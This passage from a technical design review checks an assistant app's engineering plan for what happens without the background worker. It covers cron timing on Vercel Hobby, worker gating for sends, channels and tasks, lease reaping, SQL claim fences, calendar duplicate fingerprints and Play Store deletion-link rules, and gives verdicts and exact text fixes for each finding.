  - https://vercel.com/docs/cron-jobs/usage-and-pricing: Hobby = 100 cron jobs per project, minimum interval "Once per day", precision "Per-hour (±59 min)"; a more frequent expression "will fail deployment".
  - `src/workers/agent/index.ts:18-38` (consumes `agent-jobs`: cron jobs with `continueInline`, `runAgent`), `:52-84` (knowledge sweep `setInterval`, per-process guard), `:89-104` (SIGTERM drain). No heartbeat, no tick, no scheduler. `job-queue.ts:58-60`: `isWorkerQueueEnabled()` = `WORKER_QUEUE_ENABLED === "true" && REDIS_URL`; production sets neither (plan 13, 7056).
  - D20 (111): "The worker is required where a timer is needed, and nowhere else"; readiness gates the worker only for seatbelt/full send and, from Phase 2, task creation (1036, 1074-1082, 1888, 3724, AC12 3989, AC2.8 4714, T20 8011).
  - Every row of the table below against the cited plan lines.
- Reasoning: The plan states the degraded path for M1 (all of it), seatbelt/full send, task creation, browser-as-user, legacy prompt jobs and the brief, and those statements are correct. It does not state one for six worker-only consumers (bubble wrap's M2 Send, channels v2, `AgentRun` reaping, the non-`task_create` task entry points, the real-time event route, the late-expiry/infrastructure-expiry steps), and the 7.8 "No worker" table (3767) promises a late expiry that only the worker's sweep or tick performs (5740 step 3, 8173 row 3), so on a deployment that never runs a worker a queued row is neither sent nor expired. The worker-first rollout order (10.12 M2 step 2, 7079; 11.10 preconditions 10825) protects production, so this is medium, not high: it bites a Vercel-only deployment the plan itself keeps supported (AE20 11715, 11841, 8185, Q50 13294) and any misconfigured self-host.
- Fix to apply:
  1. In 7.8 after the table ending at line 3769, add this paragraph:
     "**Without the worker.** A deployment where `isWorkerQueueEnabled()` is false (production today, any Vercel-only deployment) never creates a row whose only consumer is a worker job or a tick sub-step. Each timer-dependent behaviour is one of three kinds (table T): (1) **degrades** to a step run from `after()` or the daily sweep, with its latency stated in the UI or the docs: the brief, Sources, extraction, bootstrap, maintenance, the canary, the deletion tombstone's final purge, and the closing of orphaned `CronRun` and `AgentRun` rows; (2) **not offered**: readiness item `worker` refuses the flag or control and the Phase 1 path stays: seatbelt and full send, bubble wrap's in-app Send (the card keeps "Open in Gmail"), every task entry point, `CHANNELS_V2_ENABLED`, calendar writes and the vacation responder, `ASSISTANT_TRIGGERS_ENABLED`, browser tasks and rule-matched sends; (3) **outage** (queue enabled, heartbeat stale): rows already created wait with the paused copy and the worker's first tick on return runs or expires them; the daily sweep runs the expiry-only sub-steps as a backstop (late `queued` actions to `expired` with one new action, `sending` rows with no `sendingAt` back to `queued` with the claim cleared, tick step 10's infrastructure expiry, `AgentRun` orphans), never the executor. A `worker` readiness item blocks only that feature, never Assistant mode (D3)."
  2. Line 3767, last cell: replace "a send not claimed within 10 minutes of its window expires as late with one new action" with "a send not claimed within 10 minutes of its window expires as late with one new action, at the worker's next tick or else at the daily sweep".
  3. Add table T (the table below, columns Behaviour / Plan lines / Cadence / Routed to / Without the worker) to 7.8 after that paragraph, or as a sub-table of 5.3.8 "Scheduling by deployment" (1843-1851).
  4. In 5.1.3's readiness table (after line 1080) add one row: "`worker` (feature blockers): bubble wrap's in-app Send (M2), `CHANNELS_V2_ENABLED`, `ASSISTANT_CALENDAR_WRITES_ENABLED`, `ASSISTANT_VACATION_ENABLED` (Phase 2), `ASSISTANT_TRIGGERS_ENABLED` (Phase 3) | M2-P3 | `isWorkerQueueEnabled()` and the heartbeat (WP16)".
  5. The per-feature edits are JE-2 to JE-12.

**Table T: timer-dependent behaviours (verified)**

| # | Behaviour | Plan lines | Cadence needed | Routed to the worker/QStash explicitly? | What Hobby / no worker gets | Status |
|---|---|---|---|---|---|---|
| 1 | Daily brief at its window | 1843-1845, 1867-1874, 3765 | minute | yes (tick `briefs`, QStash one-shot) | daily sweep 14:00 UTC ±59 min; UI promises the sweep's hour (AC7.2 4751; `schedule.ts:79`) | sound |
| 2 | Brief deferred while the thread is busy | 1874, 5553, 6939 | 2-5 min | yes | three different rules (JE-9); WP10's (one re-dispatch after 120 s in the execute route's `after()`, `execute/route.ts:22` `maxDuration = 300`) works | JE-9 |
| 3 | Extraction, bootstrap, maintenance, canary | 1844-1861, 2465, 2487, 5493 | 15 min / 1 min | yes (`assistant` jobs, tick) | `after()` steps plus the daily sweep; latency stated (2465, 2487) | sound |
| 4 | Sources hourly re-sync | 1814, 1846, 5730 | 60 min by kind | yes (worker timer, later `worker:timer` lease) | once a day plus "Sync now"; stated (1814) | sound |
| 5 | Deletion tombstone final purge at `deletingAt + 15 min` | 5493, 5582, 5617 | 15 min | via `runDueAssistantSteps` on the worker timer (5493) | next daily sweep, up to ~24 h; not stated | JE-8 |
| 6 | Orphaned `CronRun` close | 3781, 5052 | daily is enough | n/a | daily sweep (`cron/trustclaw/route.ts:134-153`) | sound |
| 7 | M2 execute after the 30 s Undo (seatbelt, full send) | 1036, 3605-3611, 5962 | 30 s | yes, worker only (D15) | modes not offered (AC12 3989, AC2.8 4714) | sound |
| 8 | Bubble wrap's in-app Send (M2) | 1126, 6033, AC22.1 4867 | 30 s | yes (worker) | not gated: `sendDraft` queues a row nothing consumes | JE-2 |
| 9 | Late expiry (10 min), stale `sending` reset (2 min), `unknown` at 5 min, approval TTL, verify jobs | 3636-3643, 5740, 8173-8174 | 60 s | worker sweep / tick only | nothing runs them; 3767 promises expiry anyway | JE-1 fix 1-2 |
| 10 | Drafts nudge | 5493 (WP18) | daily | `runDueAssistantSteps` | daily sweep | sound |
| 11 | Phase 2 tick: wakes, waits, probes, chasers, routines | 3746-3756, 8169-8183, T20 8011 | 60 s | worker only | `task_create`, promotion, routines refused; five other entry points not gated | JE-5 |
| 12 | `AgentRun` lease reaping | 3732-3736, 3747, 8163, 10156 | 60 s | tick (7.8) vs "no reaper" (11.4.5) | nothing closes a killed chain's row | JE-4 |
| 13 | Channels v2: queued turns, `recoverInbound` (2 min), delivery retries (30 s / 2 min), quiet-hours release, dormancy, `payloadEnc` nulling at 24 h, pruning | 8540, 8554, 8577, 8580, 3756 | 30 s-24 h | worker only (`interactive` queue, tick) | `CHANNELS_V2_ENABLED` has no gate (8909) | JE-3 |
| 14 | Calendar writes, vacation auto-off at `endAt + 5 min` | 7486, 7898, 7932 | 30 s / 5 min | worker (7486: "no calendar write can run there before M2") | flags not gated by readiness; `vacation_auto_off` missing from the tick table | JE-1 fix 4, JE-12 |
| 15 | Real-time Composio events | 10971, 11722-11737, 13168 | seconds | worker (`composio_event`) | readiness reports them paused (10971) but the route's stale branch is unstated | JE-7 |
| 16 | Browser-as-user, browser submits, rule-matched sends | 10971, A39 13088 | minutes | worker | not offered (heartbeat gate) | sound |
| 17 | Legacy prompt jobs / routine migration | AE20 11715, 11841, 13160 | minute | worker or QStash | stay `kind = "agent"` on the daily sweep or QStash | sound |
| 18 | Radar tick every 10 min | 1815 | 10 min | QStash only (`radar/config.ts:329`) | Vercel crons `/api/radar/scan` daily and `/api/radar/roster` weekly; 1815 omits them | JE-10 |
| 19 | Knowledge timer vs the unified tick | 5730, 8001, 8169-8183 | 60 min | worker (leased) | n/a | JE-11 |
| 20 | Smoke break (main, post-plan) | none | 04:00 local | QStash where set | 14:00 UTC sweep, documented (`smoke-break/job.ts:9-10`, `docs/bot-office.md:30`); on a self-host Phase 2 tick `legacy_cron` filters `kind = 'agent'` (8182) and would drop it | Judge A (send path), Judge B (`CronJob.kind`) |
| 21 | Phase 2 connection poll | 3754, 3791, 7437 | hourly, unhealthy only | tick | n/a | JE-23 (rejected) |
| 22 | Self-host: no Vercel cron | 3716, 5730, 5877 | 60 s | worker `cron_sweep` under `worker:timer` | n/a (the worker is required on self-host, D20) | sound |


#### JE-2: Bubble wrap's M2 in-app Send queues a worker-only action with no worker gate

Covers: from F-ARCH1-5; merged: F-P1B-7

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: consistency / reliability
- Plan location: 5.1.3 line 1074 ("bubble wrap and all of M1 keep working"); 5.1.5 Sending row 1126; WP25 line 6033; WP4 `effectiveSendMode` 5204; 7.8 table 3767
- What I checked: 1074 exempts bubble wrap from the mode blockers; 5204 collapses every mode to `bubble_wrap` "while the readiness `worker` key fails"; but in M2 bubble wrap's Send is `assistant.sendDraft`, which "creates the action already approved via `tray_send` and queued with the 30 s Undo" (6033), and only the worker executes (6015) or expires it (5740 step 3). `sendDraft` has no worker or `ASSISTANT_SENDS_ENABLED` check in WP25.
- Reasoning: On a deployment with no worker queue the collapse to bubble wrap lands on a Send that queues forever. During a transient outage the plan's queue-and-wait behaviour (AC19 3996, AC21.7 4864) is intended and fine; the gap is the structural no-worker case.
- Fix to apply: 1074: replace "bubble wrap and all of M1 keep working" with "bubble wrap's drafting and all of M1 keep working; bubble wrap's in-app Send (M2) is offered only while `isWorkerQueueEnabled()` and `ASSISTANT_SENDS_ENABLED` hold, otherwise the draft card keeps M1's 'Open in Gmail'". WP25 (6033): append "`sendDraft` returns `PRECONDITION_FAILED` ('Sending needs the background worker') when `isWorkerQueueEnabled()` is false or sends are off; a stale heartbeat still queues with the paused copy (AC21.7)". Add the same clause to 1126.


#### JE-3: Channels v2 depends on worker-only drains and has no worker gate

Covers: from F-P2C-2; merged: timer part of F-P2C-6b

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: reliability
- Plan location: 11.5.1 C2 (8540), C16 (8554); 11.5.2 busy thread (8577), tick sub-steps (8580); WP45 env (8909); 7.8 tick step 10 (3756)
- What I checked: 8577 drains queued events only through a `channel_turn` job on the `interactive` queue and the tick ("the worker runs each chain in-process"); 8580 registers all recovery as tick sub-steps; 8909 `CHANNELS_V2_ENABLED` "(off: Phase 1 paths unchanged)" with no readiness condition; T20 (8011) gates tasks on the heartbeat but nothing gates channels. Main today supersedes instead of queuing (`whatsapp-segment.ts:119-123`).
- Reasoning: With the flag on and no worker, a message that finds the thread busy is acknowledged as queued and never run; `payloadEnc` is never nulled at 24 h. The reviewer's alternative (run the queued turn inline) contradicts 8577's own reason (no budget left after a 255 s segment), so the gate is the right fix.
- Fix to apply: 8909: "`CHANNELS_V2_ENABLED` (off: Phase 1 paths unchanged; takes effect only where readiness item `worker` passes, otherwise the channel routes keep main's Phase 1 paths and the Channels card says 'Needs the background worker')". Add to 11.10 M4 step 6 (10835): "on deployments with a worker only". `payloadEnc` nulling joins the daily-sweep expiry backstop (JE-1 fix 1).


#### JE-4: Interactive `AgentRun` rows: 7.8 reaps them, 11.4.5 says no reaper, and without the worker nothing closes them

Covers: from F-P2B-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: consistency / reliability
- Plan location: 7.8 lines 3732-3736 and tick step 1 (3747); 11.4.5 line 8163; 11.7 line 10156; M3 step 1 (10828)
- What I checked: 3732 "Vercel segment chain: leaseUntil = now + 5 min at each renewal" and 3747 "reaped interactive rows get an 'interrupted' bubble"; 8163 "They need no timer and no reaper of their own"; 10156 `leaseToken` "task bursts, browser tasks and HydraDB moves only". A segment killed at 300 s never reaches `markRunEnded` (`drive-run.ts:205-220`). M3 step 1 starts writing one `AgentRun` per Assistant chain on every deployment.
- Reasoning: Two sections contradict; whichever wins, a deployment without the tick leaves killed chains `running` forever. The daily sweep already closes orphaned `CronRun`s the same way (`cron/trustclaw/route.ts:134-153`).
- Fix to apply: keep 7.8's version. 8163: replace "They need no timer and no reaper of their own: each segment ends inside `RUN_STALE_MS`" with "They carry `leaseUntil = claimedAt + RUN_STALE_MS`, renewed at each handoff; the tick's `reap_runs` closes a killed chain, `tryClaimRun`'s stale takeover closes its predecessor's row, and without the worker the daily sweep's orphan pass does (7.8 'Without the worker')". 10156: drop "interactive chains use the" restriction so `leaseUntil` applies to every `AgentRun`.


#### JE-5: T20's worker gate covers three task entry points; at least five more create tasks

Covers: from F-P2B-14

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: T20 line 8011; follow-up entries 8216-8221; AC34.7
- What I checked: 8011 names `task_create`, promotion and routines; 8216-8221 add `proposeFollowUp`, `migrate_commitments`, "Chase if no reply" on a receipt and Remind/Chase on "From your sources", none gated.
- Reasoning: Without the worker those buttons write rows nothing wakes.
- Fix to apply: T20: "The check lives in the kernel's `createTask`/`createTaskOccurrence` (WP30), so every entry inherits it and returns `PRECONDITION_FAILED` ('Background tasks are paused until the background worker is back')"; extend AC34.7 to the receipt button and the Remind/Chase taps.


#### JE-6: Phase 2 on a deployment that never has the worker

Covers: from F-P2E-14

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: feasibility (rollout)
- Plan location: 11.10 preconditions (10825)
- What I checked: 10825 requires the worker for production; nothing says what a Vercel-only deployment (kept supported by AE20 11715, 8185, Q50 13294) does with Phase 2 flags; 10971 says it for Phase 3 ("Without a fresh worker heartbeat, readiness reports these features as paused").
- Reasoning: True; JE-1's rule and the readiness row (JE-1 fix 4) cover it, so only a pointer is needed.
- Fix to apply: append to 10825: "A deployment without the worker stays on Phase 1 M1 behaviour for every worker-only feature; readiness refuses their flags (7.8 'Without the worker')".


#### JE-7: The real-time event route has no stated branch for a stale heartbeat

Covers: from F-P3B-2

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low (reviewer: medium)
- Category: reliability
- Plan location: 12.4.2 (11722-11737), AC66.6 (11931), 12.9 (13168), 12 intro (10971), AE6 (11701)
- What I checked: 10971 already makes readiness report trigger jobs paused without a fresh heartbeat, and 13168 says the app enqueues a kind only when a fresh heartbeat lists it, so "silent loss with a green status" on a worker-less deployment is overstated. What is missing is the route's behaviour when the heartbeat goes stale after enabling (step 7 cannot enqueue; the row stays `received`) and the replay on return.
- Reasoning: Gap in the spec, not in the safety model; polling (AE6) is also a worker step, so nothing masks it.
- Fix to apply: 12.4.2 step 7: "enqueue `composio_event` when a fresh heartbeat lists it; otherwise leave the row `received`, answer 200 and set `IntegrationWebhook.lastErrorCode = 'no_worker'`; the tick's re-drive replays `received` rows on the worker's return". Add `enableRealtime` to the readiness feature blockers (JE-1 fix 4) and the stale case to AC66.6.


#### JE-8: The tombstone's final purge waits for the next daily sweep on Hobby

Covers: from F-P1B-11

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: WP9 line 5493; WP11 lines 5582, 5617
- What I checked: `purgeAfter = deletingAt + 15 min` (5582); `finalPurge` runs from `runDueAssistantSteps`, "called by the daily sweep ... and by the worker's timer every 60 s" (5493); no other trigger. The immediate `after(purgeInstanceFromHydra)` (5617) already runs, so the final purge is the backstop.
- Reasoning: Consistent with D36, but the text reads as a 15-minute schedule and `hydraKeyEnc` outlives the instance until then.
- Fix to apply: WP11 (5582): append "On a deployment without the worker the final purge runs at the next daily sweep, up to about 24 h later, and `hydraKeyEnc` is nulled then; the deletion dialog says 'within a day'".


#### JE-9: Busy-thread brief: three rules in three places

Covers: from F-REL-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 5.3.8 line 1874; WP10 line 5553; 10.10 line 6939
- What I checked: 1874 defers 2 min with a tick/QStash and skips the day on a sweep-only deployment; 5553 defers 5 min and, on the sweep path, re-dispatches once after 120 s from the execute route's `after()`; 6939 says 5 min / one retry after 120 s. `execute/route.ts:22` has `maxDuration = 300`, so WP10's retry fits.
- Reasoning: The reviewer saw two versions; there are three (the defer interval also differs, 2 vs 5 min). WP10 is the build spec.
- Fix to apply: 1874: replace from "a deployment with the tick or QStash sets `nextRunAt = now() + 2 min`" to the end of the bullet with "a deployment with the tick or QStash sets `nextRunAt = now() + 5 min` (publishing a new QStash one-shot where QStash fires it) and releases the lock (`brief_busy`, retryable, not counted) until the late rule skips it; on a sweep-only deployment the execute route re-dispatches the job once after 120 s (WP10), then the day is skipped as `brief_busy`".


#### JE-10: 5.3.8 names only Radar's QStash tick; production runs Radar from two Vercel crons

Covers: from F-ARCH1-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: correctness
- Plan location: 5.3.8 table row line 1815
- What I checked: `vercel.json` has `/api/radar/scan` `0 14 * * *` and `/api/radar/roster` `0 13 * * 1`; `radar/config.ts:322-329` defines the QStash schedules (`radar-tick` `*/10 * * * *`). The plan already lists all four crons at WP19 (5877) and 13.6.4 (13458). Hobby allows 100 cron jobs per project (Vercel page above), so the reviewer's "how many slots are left" is moot.
- Reasoning: Only the 5.3.8 row is incomplete.
- Fix to apply: 1815 trigger cell: "Vercel crons `/api/radar/scan` (`0 14 * * *`) and `/api/radar/roster` (`0 13 * * 1`); a QStash tick every 10 minutes where QStash is configured (`src/server/radar/config.ts:329`)".


#### JE-11: The knowledge timer stays beside the unified tick without saying so

Covers: from F-P2B-13

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: T10 (8001), tick table (8169-8183), WP16 (5730)
- What I checked: WP16 (5730) already moves the timer under the `worker:timer` lease when `CRON_SWEEP_ON_WORKER` is off, so two machines never sweep at once; the tick table has no row for it.
- Reasoning: No duplication bug; a missing statement in the tick's contract.
- Fix to apply: below the tick table (after 8183): "The knowledge timer (`SOURCES_SWEEP_MINUTES`) stays a separate worker timer under the `worker:timer` lease (WP16); it is not a tick sub-step".


#### JE-12: `vacation_auto_off` is registered as a tick step but missing from the tick table

Covers: from F-P2A-7

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: WP29 lines 7898, 7932; tick table 8169-8183
- What I checked: 7898 and 7932 call it a tick step "per 11.4.5"; the table's rows 1-13 do not list it.
- Reasoning: The tick table is the ordering and budget contract.
- Fix to apply: add after row 4 (`actions_verify`, 8174): "| 4a | `vacation_auto_off`: `VacationResponder` rows `scheduled` or `active` with `endAt + 5 min <= now` → read back, then `vacation_off` or `changed_in_gmail` | calendar (WP29) | new |".


#### JE-13: Executor contract vs Radar's protocol (claim, `sendingAt`, reset)

Covers: from F-REL-1

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low (reviewer: medium)
- Category: reliability / consistency
- Plan location: 7.7 lines 3622 (claim), 3627 (mark), 3639 (reset); 5.5 line 2941; WP16 line 5740; WP21 line 5918
- What I checked, line by line:
  - Radar action claim, `src/server/radar/actions.ts:466-469`: `where { id, status: "approved", claimToken: null }` → `status: "sending", claimToken, claimedAt`. Radar signal claim, `publish.ts:408-417`: `publishClaimToken: null, publishedAt: null` plus the verdict. Plan claim (3622): `status='queued' AND scheduledFor` window, no `claimToken IS NULL` (sufficient, because every exit from `sending` changes `status`).
  - Radar action mark, `actions.ts:505-509`: `where { id, claimToken: token, sendingAt: null }`, no status check; signal mark, `publish.ts:478-497`: `{ publishClaimToken: token, publishSendingAt: null }` in a transaction with a count check. Plan mark (3627): `WHERE id AND "claimToken"=$t AND "sendingAt" IS NULL`, the same shape, inside the gate transaction.
  - Radar recovery: `radar_action` has none (no reaper; only `release()`, `actions.ts:414-424`, which nulls `claimToken`, `claimedAt` and `sendingAt`); signals have `recoverExpiredLeases` (`tick.ts:103-121`), which nulls `publishClaimToken` and `publishClaimedAt` for claims older than `RADAR_PUBLISH.leaseMinutes` = 5 (`config.ts:349`) with no sending marker. Plan: 7.7 (3639) and 5.5 (2941) say only "returns ... to `queued`"; WP16 (5740) says "return to `queued` with the claim cleared".
- Reasoning: Radar's fence is the token, and every Radar path that takes a row out of a claim nulls it. As specified in WP16, the plan does the same, so it is equivalent to Radar's signal path and stronger than `radar_action`, which has no recovery at all. Read alone, 7.7 is weaker: without the token cleared, a stalled executor whose bind phase (two integration reads at 30 s with one retry each, 3542 and 3562, plus decrypt) outlasts the 2-minute reset can still match its token after Undo or late expiry has moved the row, and send a cancelled or expired row. The plan's rows also have more exits than Radar's (Undo, late expiry, kill-switch cancel), so a status guard on the mark is cheap defense in depth. The 2-minute window (Radar uses 5) affects only liveness once the token fence holds.
- Fix to apply: 7.7 step 3 (3627) and WP21 step 5 (5918): the mark becomes `UPDATE assistant_action SET "sendingAt"=now() WHERE id=$id AND "instanceId"=$tenant AND status='sending' AND "claimToken"=$t AND "sendingAt" IS NULL`. 7.7 (3639) and 5.5 (2941): "returns `sending` rows with no `sendingAt` whose claim is older than 2 minutes to `queued` with `claimToken` and `claimedAt` cleared (WP16), i.e. `UPDATE assistant_action SET status='queued', "claimToken"=NULL, "claimedAt"=NULL WHERE status='sending' AND "sendingAt" IS NULL AND "claimedAt" < now() - interval '2 minutes'`, as Radar's `recoverExpiredLeases` does (`src/server/radar/tick.ts:113-121`)".


#### JE-14: Smoke-break unledgered send and owner-funded spend

Covers: from F-REL-2

- Verdict: MERGED into Judge A smoke-break (send path; spend/inventory)
- Severity (judged): n/a here
- Category: contradicted
- Plan location: 7.7 (3605, 3611), 7.11 (3867-3872)
- What I checked: `send-email.ts:27-38` (`GMAIL_SEND_EMAIL`, `is_html: true`, `dangerouslySkipVersionCheck`); `run-single-job.ts:236-242` branches on the kind before `prepareAgentRun`. The distinct timer sub-point ("on Hobby it fires at the 14:00 UTC sweep, not 4 AM") is true but documented on main (`smoke-break/job.ts:9-10`, `docs/bot-office.md:30`) and degrades gracefully; it is row 20 of table T.
- Reasoning: Owned by Judge A; nothing separate to fix for timers.
- Fix to apply: none here (Judge A's plan edits).


#### JE-15: The "segment handoffs that fail" SLI has no named counter

Covers: from F-REL-3

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low (reviewer: medium)
- Category: reliability (observability)
- Plan location: 7.12 SLO row (3910); 7.10 status script (3832); 7.11 metrics (3881)
- What I checked: a failed web handoff appends the fixed notice part `SEGMENT_NOTICES.handoffFailed` to the message row and logs (`drive-run.ts:209-216`, `:243-250`); "segments per run" is already counted (3881). So the numerator exists only as a fixed string inside message JSON and Hobby logs last 1 h (3827).
- Reasoning: Measurable in principle, but only by scanning message parts; the status script needs a counter.
- Fix to apply: 3881: add "`handoff_failed`, `segment_cap` and `segment_stalled`, written where the notices are appended (`drive-run.ts`, `telegram-segment.ts`, `whatsapp-segment.ts`, `run-single-job.ts`)" to the counted metrics.


#### JE-16: Brief lateness needs the due time the claim erases

Covers: from F-REL-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low (reviewer: medium)
- Category: reliability (observability)
- Plan location: 7.12 rows (3907-3908); 7.10 (3832); worker-scaling trigger (1885)
- What I checked: `CronRun` has `startedAt`, `finishedAt` and no due column (`prisma/schema.prisma`, `model CronRun`); both claims set `nextRunAt = NULL` (`cron/trustclaw/route.ts:87-91`, `cron/qstash/route.ts:61-70`).
- Reasoning: The window could be recomputed from expression, timezone and the deterministic offset, but not after a schedule change; one column is cheaper and exact.
- Fix to apply: WP10 data model: add `CronRun.dueAt DateTime?`, written at claim from the claimed row's `nextRunAt` by the sweep, the QStash route and the tick; lateness = `startedAt - dueAt`.


#### JE-17: "The 7-day retryable streak has no Phase 1 mechanism"

Covers: from F-REL-5

- Verdict: REJECT
- Severity (judged): n/a
- Category: reliability
- Plan location: 3782, AC4 3981, 6942
- What I checked: WP9's run-single-job change (line 5513): "a separate retryable streak still pauses the job: when its failed `CronRun` rows since the last success span more than 7 days (`@@index([jobId, startedAt(sort: Desc)])`, `prisma/schema.prisma:688`), it pauses with the existing notice".
- Reasoning: The mechanism is specified on existing rows and an existing index; no new column is needed.
- Fix to apply: none.


#### JE-18: Calendar creates never match the 24 h duplicate fingerprint

Covers: from F-REL-6

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: reliability
- Plan location: 5.3.7 journal (1788-1792); 7.7 I3/I5 (3649, 3651); CAL-7 (7507); 11.3 fingerprint (7769); 11.8 M37 (10699)
- What I checked: the reviewer's general point is already handled: 11.8 extends the duplicate ask to every operation (10699: email, calendar, MCP and tool writes), and the kill-resume case is covered by the journal and `reconcileJournal` (1788-1792). But the calendar fingerprint is `sha256(operation + (calendarClientId ?? targetRef) + previewHash)` (7769, 10699), and `calendarClientId = base32hex("tc" + rootActionId)` (7507, 7721), unique per new create proposal.
- Reasoning: Two separate create proposals with identical content always differ in `calendarClientId`, so M37's promised "same operation and content within 24 h asks once" can never fire for `calendar_create` / `calendar_hold`, including in full send.
- Fix to apply: 7769 and 10699: "calendar creates and holds: `sha256(operation + calendarId + previewHash)`; other calendar operations: `sha256(operation + targetRef + previewHash)`; `calendarClientId` never enters the fingerprint". Add an AC under US-30: "Given full send and a second identical create within 24 h, Then one ask".


#### JE-19: `*.pg.test.ts` would run under the default `pnpm test`

Covers: from F-REL-7

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: correctness
- Plan location: 7.14 (3965); WP13 (5675-5677); DoD (7132)
- What I checked: `vitest.config.ts` `include: ["src/**/*.test.{ts,tsx}"]`, `exclude: ["node_modules/**", "e2e/**"]` (matches `x.pg.test.ts`); `package.json:38-42` has no `test:pg`. WP13 adds `vitest.pg.config.ts` (5675) and the DoD requires "`pnpm test` stays green without a database" (7132), but no line excludes them from the default config.
- Reasoning: The outcome is required; the mechanism is missing.
- Fix to apply: WP13 (after 5675): "`vitest.config.ts` adds `**/*.pg.test.ts` to `exclude`".


#### JE-20: The Sources lock is not renewed at checkpoint writes

Covers: from F-REL-9

- Verdict: ACCEPT
- Severity (judged): low
- Category: correctness
- Plan location: 7.8 lock table (3703)
- What I checked: `sync-runner.ts:351-353` stamps `syncLockedAt` once at claim; the checkpoint write (`:514-522`) is fenced on `syncLockedBy` and updates only `checkpoint`/`backfillCompletedAt`; `sync-due.ts:8` `PER_SOURCE_BUDGET_MS = 90_000`.
- Reasoning: Safe in practice, but 1853 tells WP9 to model on this runner.
- Fix to apply: 3703 Renewal cell: "none; each sync is bounded to 90 s (`sync-due.ts:8`), inside the 10-minute stale window".


#### JE-21: The `maxRetries` inventory is stale

Covers: from F-REL-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: correctness
- Plan location: 7.5 line 3538
- What I checked: `grep -rn maxRetries src` → `quality-model.ts:28` (0), `get-meeting-prep.ts:126` (0), `brief/get-brief.ts:67` (0, `564abb8`), `office/smoke-break/run.ts:236`, `:438` (1).
- Reasoning: 7.5 is WP4's audit list.
- Fix to apply: 3538: "...except the Radar judge, meeting prep and the brief's mail sorting, which set 0, and the smoke break, which sets 1 (`quality-model.ts:28`, `get-meeting-prep.ts:126`, `brief/get-brief.ts:67`, `smoke-break/run.ts:236`, `:438`)".


#### JE-22: A brief segment holds two fenced claims with no stated order

Covers: from F-REL-11

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: reliability
- Plan location: 7.8 M1 (3714); 5.2 (1220); WP10 `prepareBriefRun` steps 3 and 5 (5541, 5543)
- What I checked: the cron lock is taken first by the sweep/QStash claim and the thread claim at step 3 (5541); later segments "keep the claim with `handOffRun`, carried in the cron continuation token" (5543) next to `handOffCronLock`; nothing says what happens when one handoff succeeds and the other fails.
- Reasoning: The order is implied for the first segment, unstated for handoffs and failure.
- Fix to apply: 3714: append "A brief segment hands off the thread claim first; if it is lost (a Stop on the thread) the chain ends, the `CronRun` is finalized once, fenced on `invocationId`, as `brief_busy` (retryable), and the job lock is released; the job lock is never moved while the thread claim is lost".


#### JE-23: "The connection-status poll has no cadence"

Covers: from F-REL-12

- Verdict: REJECT
- Severity (judged): n/a
- Category: reliability
- Plan location: 3754, 3791
- What I checked: WP34 (7437): sub-step `connection_poll` runs "each instance with an unhealthy row: `IntegrationProvider.listConnections` once an hour".
- Reasoning: The cadence and scope are specified; the reviewer read only the summary lines.
- Fix to apply: none (optional cross-reference at 3791: "(hourly, unhealthy instances only, WP34)").


#### JE-24: Line drift in `run-single-job.ts`, `radar/config.ts`, `schema.prisma`

Covers: from F-REL-13

- Verdict: MERGED into Judge B line-drift
- Severity (judged): n/a here
- Category: correctness
- Plan location: as listed in F-REL-13
- What I checked: `run-single-job.ts:236-242` is the smoke-break branch inserted by `70524d0`, which shifted later lines.
- Reasoning: Owned by Judge B.
- Fix to apply: none here.


#### JE-25: Smoke-break send contradicts 12.5/13 send controls; `office_smoke_break` missing from the off-Vercel cron inventory

Covers: from F-P3C-1

- Verdict: MERGED (send path: Judge A smoke-break; the inventory and `legacy_cron` kind filter: Judge B `CronJob.kind`)
- Severity (judged): n/a here
- Category: contradicted
- Plan location: 13.10 table A4 (13766); 12.5.10 (12292); 13.6.4 (13458); tick `legacy_cron` (8182)
- What I checked: 8182 runs only "due `kind = 'agent'` jobs" off Vercel, so a Phase 2 self-host would stop firing `office_smoke_break`; `run-single-job.ts:236-242`.
- Reasoning: Both sub-points belong to existing clusters; recorded as table T row 20.
- Fix to apply: none here.


#### JE-26: Google Play also requires a web deletion link declared in Data safety

Covers: from F-P3C-2

- Verdict: ACCEPT
- Severity (judged): medium
- Category: feasibility
- Plan location: 12.5.2 store obligations (12126); WP79 (12467)
- What I checked: https://support.google.com/googleplay/android-developer/answer/13327111: apps with account creation must "provide users with an in-app path to delete their app accounts" and "provide a web link resource where users can request app account deletion", and "provide the web link within your Data safety form". The plan names only Apple 5.1.1(v) and the in-app flow; deletion UI lives in Settings (`delete-account-dialog.tsx`, 9624) with no public URL named.
- Reasoning: A missing web deletion link blocks the Play listing.
- Fix to apply: 12126, after the 5.1.1(v) sentence: "Google Play also requires a web link where users can request deletion, declared in the Data safety form (Play Console help 13327111): `/account/delete`, a public page that signs the user in and opens the WP53 deletion dialog". Add "the Play deletion URL" to WP79's `docs/mobile-release.md` list (12467).


#### JE-27: Phone voice depends on the separate Python voice worker, unpackaged for self-host, and BYO realtime voice has no mechanism

Covers: from F-P3C-3

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: feasibility
- Plan location: N9 (12105); 12.5.5 (12158-12163); 12.5.10 "Already fine" (12292); WP19 compose (5857); WP79 (12463-12469); WP85 (12529-12535); 11.6.7 (9277)
